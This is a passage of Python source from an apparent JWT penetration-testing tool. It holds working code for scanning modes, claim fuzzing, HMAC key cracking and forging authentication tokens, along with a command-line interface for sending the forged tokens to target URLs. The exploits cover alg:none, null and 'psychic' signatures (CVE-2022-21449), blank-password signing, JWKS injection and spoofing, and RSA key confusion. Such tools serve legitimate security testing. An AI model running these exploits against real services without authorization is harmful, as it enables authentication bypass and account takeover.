        timestamp = datetime.fromtimestamp(int(payloadDict["exp"]))
        cprintc(
            '[+] Try waiting for the token to expire ("exp" value set to: '
            + timestamp.strftime("%Y-%m-%d %H:%M:%S")
            + " (UTC))",
            "green",
        )
        cprintc("Check if still working once expired.", "cyan")
    except:
        pass


def scanModeErrors():
    cprintc("\nLAUNCHING SCAN: Forced Errors", "magenta")
    # Inject dangerous content-types into existing header claims
    injectEachHeader(None)
    injectEachHeader(True)
    injectEachHeader(False)
    injectEachHeader("jwt_tool")
    injectEachHeader(0)
    # Inject dangerous content-types into existing payload claims
    injectEachPayload(None)
    injectEachPayload(True)
    injectEachPayload(False)
    injectEachPayload("jwt_tool")
    injectEachPayload(0)
    cprintc("Scanning mode completed: review the above results.\n", "magenta")


def scanModeCommonClaims():
    cprintc("\nLAUNCHING SCAN: Common Claim Injection", "magenta")
    # Inject external URLs into common claims
    with open(
        config["input"]["commonHeaders"], "r", encoding="utf-8", errors="ignore"
    ) as commonHeaders:
        nextHeader = commonHeaders.readline().rstrip()
        while nextHeader:
            injectExternalInteractionHeader(
                config["services"]["httplistener"] + "/inject_common_", nextHeader
            )
            nextHeader = commonHeaders.readline().rstrip()
    with open(
        config["input"]["commonPayloads"], "r", encoding="utf-8", errors="ignore"
    ) as commonPayloads:
        nextPayload = commonPayloads.readline().rstrip()
        while nextPayload:
            injectExternalInteractionPayload(
                config["services"]["httplistener"] + "/inject_common_", nextPayload
            )
            nextPayload = commonPayloads.readline().rstrip()
    # Inject dangerous content-types into common claims
    injectCommonClaims(None)
    injectCommonClaims(True)
    injectCommonClaims(False)
    injectCommonClaims("jwt_tool")
    injectCommonClaims(0)

    cprintc("Scanning mode completed: review the above results.\n", "magenta")


def injectCommonClaims(contentVal):
    with open(
        config["input"]["commonHeaders"], "r", encoding="utf-8", errors="ignore"
    ) as commonHeaders:
        nextHeader = commonHeaders.readline().rstrip()
        while nextHeader:
            origVal = ""
            try:
                origVal = headerDict[nextHeader]
            except:
                pass
            headerDict[nextHeader] = contentVal
            newContents = genContents(headerDict, payloadDict)
            jwtOut(
                newContents + "." + sig,
                "Injected "
                + str(contentVal)
                + " into Common Header Claim: "
                + str(nextHeader),
            )
            if origVal != "":
                headerDict[nextHeader] = origVal
            else:
                del headerDict[nextHeader]
            nextHeader = commonHeaders.readline().rstrip()
    with open(
        config["input"]["commonPayloads"], "r", encoding="utf-8", errors="ignore"
    ) as commonPayloads:
        nextPayload = commonPayloads.readline().rstrip()
        while nextPayload:
            origVal = ""
            try:
                origVal = payloadDict[nextPayload]
            except:
                pass
            payloadDict[nextPayload] = contentVal
            newContents = genContents(headerDict, payloadDict)
            jwtOut(
                newContents + "." + sig,
                "Injected "
                + str(contentVal)
                + " into Common Payload Claim: "
                + str(nextPayload),
            )
            if origVal != "":
                payloadDict[nextPayload] = origVal
            else:
                del payloadDict[nextPayload]
            nextPayload = commonPayloads.readline().rstrip()


def injectEachHeader(contentVal):
    for headerClaim in headerDict:
        origVal = headerDict[headerClaim]
        headerDict[headerClaim] = contentVal
        newContents = genContents(headerDict, payloadDict)
        jwtOut(
            newContents + "." + sig,
            "Injected " + str(contentVal) + " into Header Claim: " + str(headerClaim),
        )
        headerDict[headerClaim] = origVal


def injectEachPayload(contentVal):
    for payloadClaim in payloadDict:
        origVal = payloadDict[payloadClaim]
        payloadDict[payloadClaim] = contentVal
        newContents = genContents(headerDict, payloadDict)
        jwtOut(
            newContents + "." + sig,
            "Injected " + str(contentVal) + " into Payload Claim: " + str(payloadClaim),
        )
        payloadDict[payloadClaim] = origVal


def injectExternalInteractionHeader(listenerUrl, headerClaim):
    injectUrl = listenerUrl + headerClaim
    origVal = ""
    try:
        origVal = headerDict[headerClaim]
    except:
        pass
    headerDict[headerClaim] = injectUrl
    newContents = genContents(headerDict, payloadDict)
    jwtOut(
        newContents + "." + sig,
        "Injected " + str(injectUrl) + " into Header Claim: " + str(headerClaim),
    )
    if origVal != "":
        headerDict[headerClaim] = origVal
    else:
        del headerDict[headerClaim]


def injectExternalInteractionPayload(listenerUrl, payloadClaim):
    injectUrl = listenerUrl + payloadClaim
    origVal = ""
    try:
        origVal = payloadDict[payloadClaim]
    except:
        pass
    payloadDict[payloadClaim] = injectUrl
    newContents = genContents(headerDict, payloadDict)
    jwtOut(
        newContents + "." + sig,
        "Injected " + str(injectUrl) + " into Payload Claim: " + str(payloadClaim),
    )
    if origVal != "":
        payloadDict[payloadClaim] = origVal
    else:
        del payloadDict[payloadClaim]


# def kidInjectAttacks():
#     with open(config['argvals']['injectionfile'], "r", encoding='utf-8', errors='ignore') as valLst:
#         nextVal = valLst.readline()
#         while nextVal:
#             newheadDict, newHeadB64 = injectheaderclaim(config['argvals']['headerclaim'], nextVal.rstrip())
#             newContents = genContents(newheadDict, payloadDict)
#             jwtOut(newContents+"."+sig, "Injected kid claim", desc)
#             nextVal = valLst.readline()


def reflectedClaims():
    checkVal = (
        "jwt_inject_"
        + hashlib.md5(datetime.now().strftime("%Y-%m-%d %H:%M:%S").encode()).hexdigest()
        + "_"
    )
    for claim in payloadDict:
        tmpValue = payloadDict[claim]
        payloadDict[claim] = checkVal + claim
        tmpContents = base64e(headerDict) + "." + base64e(payloadDict)
        jwtOut(
            tmpContents + "." + sig,
            "Claim processing check in " + claim + " claim",
            "Token sent to check if the signature is checked before the "
            + claim
            + " claim is processed",
        )
        if checkVal + claim in config["argvals"]["rescontent"]:
            cprintc(
                "Injected value in "
                + claim
                + " claim was observed - "
                + checkVal
                + claim,
                "red",
            )
        payloadDict[claim] = tmpValue


def preScan():
    cprintc("Running prescan checks...", "cyan")
    jwtOut(jwt, "Prescan: original token", "Prescan: original token")
    if config["argvals"]["canaryvalue"]:
        if config["argvals"]["canaryvalue"] not in config["argvals"]["rescontent"]:
            cprintc(
                "Canary value ("
                + config["argvals"]["canaryvalue"]
                + ") was not found in base request - check that this token is valid and you are still logged in",
                "red",
            )
            shallWeGoOn = input('Do you wish to continue anyway? ("Y" or "N")')
            if shallWeGoOn == "N":
                exit(1)
            elif shallWeGoOn == "n":
                exit(1)
    origResSize, origResCode = (
        config["argvals"]["ressize"],
        config["argvals"]["rescode"],
    )
    jwtOut("null", "Prescan: no token", "Prescan: no token")
    nullResSize, nullResCode = (
        config["argvals"]["ressize"],
        config["argvals"]["rescode"],
    )
    if config["argvals"]["canaryvalue"] == "":
        if origResCode == nullResCode:
            cprintc(
                'Valid and missing token requests return the same Status Code.\nYou should probably specify something from the page that identifies the user is logged-in (e.g. -cv "Welcome back, ticarpi!")',
                "red",
            )
            shallWeGoOn = input('Do you wish to continue anyway? ("Y" or "N")')
            if shallWeGoOn == "N":
                exit(1)
            elif shallWeGoOn == "n":
                exit(1)
    jwtTweak = contents.decode() + "." + sig[:-4]
    jwtOut(
        jwtTweak,
        "Prescan: Broken signature",
        "This token was sent to check if the signature is being checked",
    )
    jwtOut(jwt, "Prescan: repeat original token", "Prescan: repeat original token")
    if origResCode != config["argvals"]["rescode"]:
        cprintc(
            "Original token not working after invalid submission. Testing will need to be done manually, re-authenticating after each invalid submission",
            "red",
        )
        exit(1)


def runScanning():
    cprintc("Running Scanning Module:", "cyan")
    preScan()
    if config["argvals"]["scanMode"] == "pb":
        scanModePlaybook()
    if config["argvals"]["scanMode"] == "er":
        scanModeErrors()
    if config["argvals"]["scanMode"] == "cc":
        scanModeCommonClaims()
    if config["argvals"]["scanMode"] == "at":
        scanModePlaybook()
        scanModeErrors()
        scanModeCommonClaims()


def runExploits(headerDict, payloadDict):
    if args.exploit:
        if args.exploit == "a":
            noneToks = checkAlgNone(headerDict, payloadDict)
            zippedToks = dict(
                zip(
                    noneToks,
                    ['"alg":"none"', '"alg":"None"', '"alg":"NONE"', '"alg":"nOnE"'],
                )
            )
            for noneTok in zippedToks:
                desc = (
                    "EXPLOIT: "
                    + zippedToks[noneTok]
                    + " - this is an exploit targeting the debug feature that allows a token to have no signature\n(This will only be valid on unpatched implementations of JWT.)"
                )
                jwtOut(noneTok, "Exploit: " + zippedToks[noneTok], desc)
        elif args.exploit == "n":
            jwtNull = checkNullSig(contents)
            desc = "EXPLOIT: null signature\n(This will only be valid on unpatched implementations of JWT.)"
            jwtOut(jwtNull, "Exploit: Null signature", desc)
        elif args.exploit == "p":
            jwtPsy = checkPsySig(headerDict, payloadDict)
            desc = "EXPLOIT: Psychic Signature (CVE-2022-21449)\n(This will only be valid on unpatched implementations of JWT.)"
            jwtOut(jwtPsy, "Exploit: Psychic Signature (CVE-2022-21449)", desc)
        elif args.exploit == "b":
            key = ""
            newSig, newContents = signTokenHS(headerDict, payloadDict, key, 256)
            jwtBlankPw = newContents + "." + newSig
            desc = "EXPLOIT: Blank password accepted in signature\n(This will only be valid on unpatched implementations of JWT.)"
            jwtOut(jwtBlankPw, "Exploit: Blank password accepted in signature", desc)
        elif args.exploit == "i":
            newSig, newContents = jwksEmbed(headerDict, payloadDict)
            desc = "EXPLOIT: injected JWKS\n(This will only be valid on unpatched implementations of JWT.)"
            jwtOut(newContents + "." + newSig, "Injected JWKS", desc)
        elif args.exploit == "s":
            if config["services"]["jwksloc"]:
                jku = config["services"]["jwksloc"]
            else:
                jku = config["services"]["jwksdynamic"]
            newContents, newSig = exportJWKS(jku)
            if (
                config["services"]["jwksloc"]
                and config["services"]["jwksloc"] == args.jwksurl
            ):
                cprintc(
                    "Paste this JWKS into a file at the following location before submitting token request: "
                    + jku
                    + "\n(JWKS file used: "
                    + config["crypto"]["jwks"]
                    + ")\n"
                    + str(config["crypto"]["jwks"])
                    + "",
                    "cyan",
                )
            desc = "Signed with JWKS at " + jku
            jwtOut(newContents + "." + newSig, "Spoof JWKS", desc)
        elif args.exploit == "k":
            if config["crypto"]["pubkey"]:
                newTok, newSig = checkPubKeyExploit(
                    headerDict, payloadDict, config["crypto"]["pubkey"]
                )
                desc = "EXPLOIT: Key-Confusion attack (signing using the Public Key as the HMAC secret)\n(This will only be valid on unpatched implementations of JWT.)"
                jwtOut(newTok + "." + newSig, "RSA Key Confusion Exploit", desc)
            else:
                cprintc("No Public Key provided (-pk)\n", "red")
                parser.print_usage()


def runActions(headerDict, payloadDict):
    if args.tamper:
        tamperToken(payloadDict, headerDict, sig)
        exit(1)
    if args.verify:
        if args.pubkey:
            algType = headerDict["alg"][0:2]
            if algType == "RS":
                if args.pubkey:
                    verifyTokenRSA(headerDict, payloadDict, sig, args.pubkey)
                else:
                    verifyTokenRSA(headerDict, payloadDict, sig, config["crypto"]["pubkey"])
                exit(1)
            elif algType == "ES":
                if config["crypto"]["pubkey"]:
                    verifyTokenEC(headerDict, payloadDict, sig, config["crypto"]["pubkey"])
                else:
                    cprintc("No Public Key provided (-pk)\n", "red")
                    parser.print_usage()
                exit(1)
            elif algType == "PS":
                if config["crypto"]["pubkey"]:
                    verifyTokenPSS(headerDict, payloadDict, sig, config["crypto"]["pubkey"])
                else:
                    cprintc("No Public Key provided (-pk)\n", "red")
                    parser.print_usage()
                exit(1)
            else:
                cprintc("Algorithm not supported for verification", "red")
                exit(1)
        elif args.jwksfile:
            parseJWKS(config["crypto"]["jwks"])
        else:
            cprintc("No Public Key or JWKS file provided (-pk/-jw)\n", "red")
            parser.print_usage()
        exit(1)
    runExploits(headerDict, payloadDict)
    if args.crack:
        if args.password:
            cprintc("Password provided, checking if valid...", "cyan")
            checkSig(sig, contents, config["argvals"]["key"])
        elif args.dict:
            crackSig(sig, contents)
        elif args.keyfile:
            checkSigKid(sig, contents)
        else:
            cprintc(
                "No cracking option supplied:\nPlease specify a password/dictionary/Public Key\n",
                "red",
            )
            parser.print_usage()
        exit(1)
    if args.query and config["argvals"]["sigType"] != "":
        signingToken(headerDict, payloadDict)


def printLogo():
    print()
    print(
        "   \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\\ \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\\      \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\\ \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\\  \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\\                  \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\\ "
    )
    print(
        "   \\__\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m | \x1b[48;5;24m \x1b[0m\\  \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |\\__\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m  __| \\__\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m  __|                 \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |"
    )
    print(
        "      \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\\ \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |   \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |       \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m | \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\\   \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\\  \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |"
    )
    print(
        "      \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\\\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |   \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |       \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m  __\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\\ \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m  __\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\\ \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |"
    )
    print(
        "\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\\   \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m  _\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |   \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |       \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |  \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |  \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |"
    )
    print(
        "\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |  \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m  / \\\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |   \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |       \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |  \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |  \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |"
    )
    print(
        "\\\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m  |\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m  /   \\\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |   \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |       \x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |\\\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m  |\\\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m  |\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m |"
    )
    print(
        " \\______/ \\__/     \\__|   \\__|\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\x1b[48;5;24m \x1b[0m\\__| \\______/  \\______/ \\__|"
    )
    print(
        " \x1b[36mVersion "
        + jwttoolvers
        + "          \x1b[0m      \\______|             \x1b[36m@ticarpi\x1b[0m      "
    )
    print()


if __name__ == "__main__":
    parser = argparse.ArgumentParser(
        epilog="If you don't have a token, try this one:\neyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJsb2dpbiI6InRpY2FycGkifQ.bsSwqj2c2uI9n7-ajmi3ixVGhPUiY7jO9SUn9dm15Po",
        formatter_class=argparse.RawTextHelpFormatter,
    )
    parser.add_argument(
        "jwt",
        nargs="?",
        type=str,
        help="the JWT to tinker with (no need to specify if in header/cookies)",
    )
    parser.add_argument("-b", "--bare", action="store_true", help="return TOKENS ONLY")
    parser.add_argument(
        "-t",
        "--targeturl",
        action="store",
        help="URL to send HTTP request to with new JWT",
    )
    parser.add_argument("-r", "--request", help="HTTP request file to use as a target")
    parser.add_argument("-rt", "--rate", type=int, help="Maximum requests per minute")
    parser.add_argument("-i", "--insecure", action="store_true", help="Use HTTP for a relative request target")
    parser.add_argument(
        "-rc",
        "--cookies",
        action="store",
        help="request cookies to send with the forged HTTP request",
    )
    parser.add_argument(
        "-rh",
        "--headers",
        action="append",
        help="request headers to send with the forged HTTP request (can be used multiple times for additional headers)",
    )
    parser.add_argument(
        "-pd",
        "--postdata",
        action="store",
        help="text string that contains all the data to be sent in a POST request",
    )
    parser.add_argument(
        "-cv",
        "--canaryvalue",
        action="store",
        help='text string that appears in response for valid token (e.g. "Welcome, ticarpi")',
    )
    parser.add_argument(
        "-np",
        "--noproxy",
        action="store_true",
        help="disable proxy for current request (change in jwtconf.ini if permanent)",
    )
    parser.add_argument(
        "-nr",
        "--noredir",
        action="store_true",
        help="disable redirects for current request (change in jwtconf.ini if permanent)",
    )
    parser.add_argument(
        "-M",
        "--mode",
        action="store",
        help="Scanning mode:\npb = playbook audit\ner = fuzz existing claims to force errors\ncc = fuzz common claims\nat - All Tests!",
    )
    parser.add_argument(
        "-X",
        "--exploit",
        action="store",
        help="eXploit known vulnerabilities:\na = alg:none\nn = null signature\nb = blank password accepted in signature\np = psychic signature accepted in ECDSA signing\ns = spoof JWKS (specify JWKS URL with -ju, or set in jwtconf.ini to automate this attack)\nk = key confusion (specify public key with -pk)\ni = inject inline JWKS",
    )
    parser.add_argument(
        "-ju",
        "--jwksurl",
        action="store",
        help="URL location where you can host a spoofed JWKS",
    )
    parser.add_argument(
        "-S",
        "--sign",
        action="store",
        help="sign the resulting token:\nhs256/hs384/hs512 = HMAC-SHA signing (specify a secret with -k/-p)\nrs256/rs384/rs512 = RSA signing (specify an RSA private key with -pr)\nes256/es384/es512 = Elliptic Curve signing (specify an EC private key with -pr)\nps256/ps384/ps512 = PSS-RSA signing (specify an RSA private key with -pr)",
    )
    parser.add_argument(
        "-pr", "--privkey", action="store", help="Private Key for Asymmetric crypto"
    )
    parser.add_argument(
        "-T",
        "--tamper",
        action="store_true",
        help="tamper with the JWT contents\n(set signing options with -S or use exploits with -X)",
    )
    parser.add_argument(
        "-hc", "--headerclaim", action="append", help="Header claim to tamper with"
    )
    parser.add_argument(
        "-pc", "--payloadclaim", action="append", help="Payload claim to tamper with"
    )
    parser.add_argument(
        "-hv",
        "--headervalue",
        action="append",
        help="Value (or file containing values) to inject into tampered header claim",
    )
    parser.add_argument(
        "-pv",
        "--payloadvalue",
        action="append",
        help="Value (or file containing values) to inject into tampered payload claim",
    )
    parser.add_argument(
        "-C",
        "--crack",
        action="store_true",
        help="crack key for an HMAC-SHA token\n(specify -d/-p/-kf)",
    )
    parser.add_argument(
        "-d", "--dict", action="store", help="dictionary file for cracking"
    )
    parser.add_argument(
        "-p", "--password", action="store", help="password for cracking"
    )
    parser.add_argument(
        "-kf",
        "--keyfile",
        action="store",
        help="keyfile for cracking (when signed with 'kid' attacks)",
    )
    parser.add_argument(
        "-V",
        "--verify",
        action="store_true",
        help="verify the RSA signature against a Public Key\n(specify -pk/-jw)",
    )
    parser.add_argument(
        "-pk", "--pubkey", action="store", help="Public Key for Asymmetric crypto"
    )
    parser.add_argument(
        "-jw",
        "--jwksfile",
        action="store",
        help="JSON Web Key Store for Asymmetric crypto",
    )
    parser.add_argument(
        "-Q",
        "--query",
        action="store",
        help="Query a token ID against the logfile to see the details of that request\ne.g. -Q jwttool_46820e62fe25c10a3f5498e426a9f03a",
    )
    parser.add_argument(
        "-v",
        "--verbose",
        action="store_true",
        help="When parsing and printing, produce (slightly more) verbose output.",
    )
    args = parser.parse_args()
    if args.rate is not None:
        try:
            setRateLimit(args.rate)
        except ValueError as err:
            parser.error(str(err))
    if args.request and args.targeturl:
        parser.error("--request and --targeturl cannot be used together")
    if not args.bare:
        printLogo()
    try:
        path = os.path.expanduser("~/.jwt_tool")
        if not os.path.exists(path):
            os.makedirs(path)
    except:
        path = sys.path[0]
    logFilename = path + "/logs.txt"
    configFileName = path + "/jwtconf.ini"
    config = configparser.ConfigParser(delimiters=("=",))
    if os.path.isfile(configFileName):
        config.read(configFileName)
    else:
        cprintc("No config file yet created.\nRunning config setup.", "cyan")
        createConfig()
    if config["services"]["jwt_tool_version"] != jwttoolvers:
        cprintc(
            "Config file showing wrong version ("
            + config["services"]["jwt_tool_version"]
            + " vs "
            + jwttoolvers
            + ")",
            "red",
        )
        cprintc(
            "Current config file has been backed up as '"
            + path
            + "/old_("
            + config["services"]["jwt_tool_version"]
            + ")_jwtconf.ini' and a new config generated.\nPlease review and manually transfer any custom options you have set.",
            "red",
        )
        os.rename(
            configFileName,
            path + "/old_(" + config["services"]["jwt_tool_version"] + ")_jwtconf.ini",
        )
        createConfig()
        exit(1)
    with open(path + "/null.txt", "w") as nullfile:
        pass
    findJWT = ""
    if args.request:
        try:
            method, requestUrl, requestHeaders, requestCookies, requestBody = parseRequestFile(
                args.request, args.insecure
            )
        except (OSError, ValueError) as err:
            parser.error(str(err))
        config["argvals"]["reqMode"] = method
        args.targeturl = requestUrl
        args.headers = requestHeaders + (args.headers or [])
        args.cookies = "; ".join(part for part in (requestCookies, args.cookies) if part)
        if args.postdata is None:
            args.postdata = requestBody
    if args.targeturl:
        if args.cookies or args.headers or args.postdata:
            jwt_count = 0
            jwt_locations = []

            if args.cookies and re.search(
                r"eyJ[A-Za-z0-9_\/+-]*\.eyJ[A-Za-z0-9_\/+-]*\.[A-Za-z0-9._\/+-]*",
                args.cookies,
            ):
                jwt_count += 1
                jwt_locations.append("cookie")

            if args.headers and re.search(
                r"eyJ[A-Za-z0-9_\/+-]*\.eyJ[A-Za-z0-9_\/+-]*\.[A-Za-z0-9._\/+-]*",
                str(args.headers),
            ):
                jwt_count += 1
                jwt_locations.append("headers")

            if args.postdata and re.search(
                r"eyJ[A-Za-z0-9_\/+-]*\.eyJ[A-Za-z0-9_\/+-]*\.[A-Za-z0-9._\/+-]*",
                str(args.postdata),
            ):
                jwt_count += 1
                jwt_locations.append("post data")

            if jwt_count > 1:
                cprintc(
                    "Too many tokens! JWT in more than one place: cookie, header, POST data",
                    "red",
                )
                exit(1)

            if args.cookies:
                try:
                    if re.search(
                        r"eyJ[A-Za-z0-9_\/+-]*\.eyJ[A-Za-z0-9_\/+-]*\.[A-Za-z0-9._\/+-]*",
                        args.cookies,
                    ):
                        config["argvals"]["headerloc"] = "cookies"
                except:
                    cprintc("Invalid cookie formatting", "red")
                    exit(1)

            if args.headers:
                try:
                    if re.search(
                        r"eyJ[A-Za-z0-9_\/+-]*\.eyJ[A-Za-z0-9_\/+-]*\.[A-Za-z0-9._\/+-]*",
                        str(args.headers),
                    ):
                        config["argvals"]["headerloc"] = "headers"
                except:
                    cprintc("Invalid header formatting", "red")
                    exit(1)

            if args.postdata:
                try:
                    if re.search(
                        r"eyJ[A-Za-z0-9_\/+-]*\.eyJ[A-Za-z0-9_\/+-]*\.[A-Za-z0-9._\/+-]*",
                        str(args.postdata),
                    ):
                        config["argvals"]["headerloc"] = "postdata"
                except:
                    cprintc("Invalid postdata formatting", "red")
                    exit(1)

            searchString = " | ".join(
                [str(args.cookies), str(args.headers), str(args.postdata)]
            )

            try:
                findJWT = re.search(
                    r"eyJ[A-Za-z0-9_\/+-]*\.eyJ[A-Za-z0-9_\/+-]*\.[A-Za-z0-9._\/+-]*",
                    searchString,
                )[0]
            except:
                cprintc("Cannot find a valid JWT", "red")
                cprintc(searchString, "cyan")
                exit(1)
    if args.query:
        jwt = searchLog(args.query)
    elif args.jwt:
        jwt = args.jwt
        cprintc("Original JWT: " + findJWT + "\n", "cyan")
    elif findJWT:
        jwt = findJWT
        cprintc("Original JWT: " + findJWT + "\n", "cyan")
    else:
        parser.print_usage()
        cprintc("No JWT provided", "red")
        exit(1)
    if args.mode:
        if args.mode not in ["pb", "er", "cc", "at"]:
            parser.print_usage()
            cprintc(
                "\nPlease choose a scanning mode (e.g. -M pb):\npb = playbook\ner = force errors\ncc = fuzz common claims\nat = all tests",
                "red",
            )
            exit(1)
        else:
            config["argvals"]["scanMode"] = args.mode
    if args.exploit:
        if args.exploit not in ["a", "n", "b", "s", "i", "k", "p"]:
            parser.print_usage()
            cprintc(
                "\nPlease choose an exploit (e.g. -X a):\na = alg:none\nn = null signature\nb = blank password accepted in signature\np = psychic signature accepted in ECDSA signing\ns = spoof JWKS (specify JWKS URL with -ju, or set in jwtconf.ini to automate this attack)\nk = key confusion (specify public key with -pk)\ni = inject inline JWKS",
                "red",
            )
            exit(1)
        else:
            config["argvals"]["exploitType"] = args.exploit
    if args.sign:
        if args.sign not in [
            "hs256",
            "hs384",
            "hs512",
            "rs256",
            "rs384",
            "rs512",
            "es256",
            "es384",
            "es512",
            "ps256",
            "ps384",
            "ps512",
        ]:
            parser.print_usage()
            cprintc("\nPlease choose a signature option (e.g. -S hs256)", "red")
            exit(1)
        else:
            config["argvals"]["sigType"] = args.sign
    headerDict, payloadDict, sig, contents = validateToken(jwt)
    config["argvals"]["overridesub"] = "false"
    if args.targeturl:
        config["argvals"]["targetUrl"] = args.targeturl.replace("%", "%%")
    if args.cookies:
        config["argvals"]["cookies"] = args.cookies.replace("%", "%%")
    if args.headers:
        config["argvals"]["header"] = str(args.headers)
    if args.dict:
        config["argvals"]["keyList"] = args.dict
    if args.keyfile:
        config["argvals"]["keyFile"] = args.keyfile
    if args.password:
        config["argvals"]["key"] = args.password
    if args.pubkey:
        config["crypto"]["pubkey"] = args.pubkey
    if args.privkey:
        config["crypto"]["privkey"] = args.privkey
    if args.jwksfile:
        config["crypto"]["jwks"] = args.jwksfile
    if args.jwksurl:
        config["services"]["jwksloc"] = args.jwksurl
    if args.payloadclaim:
        config["argvals"]["payloadclaim"] = str(args.payloadclaim)
    if args.headerclaim:
        config["argvals"]["headerclaim"] = str(args.headerclaim)
    if args.payloadvalue:
        config["argvals"]["payloadvalue"] = str(args.payloadvalue)
    if args.headervalue:
        config["argvals"]["headervalue"] = str(args.headervalue)
    if args.postdata:
        config["argvals"]["postData"] = args.postdata.replace("%", "%%")
    if args.canaryvalue:
        config["argvals"]["canaryvalue"] = args.canaryvalue
    if args.noproxy:
        config["services"]["proxy"] = "False"
    if args.noredir:
        config["services"]["redir"] = "False"

    if (
        not args.crack
        and not args.exploit
        and not args.verify
        and not args.tamper
    ):
        rejigToken(headerDict, payloadDict, sig)
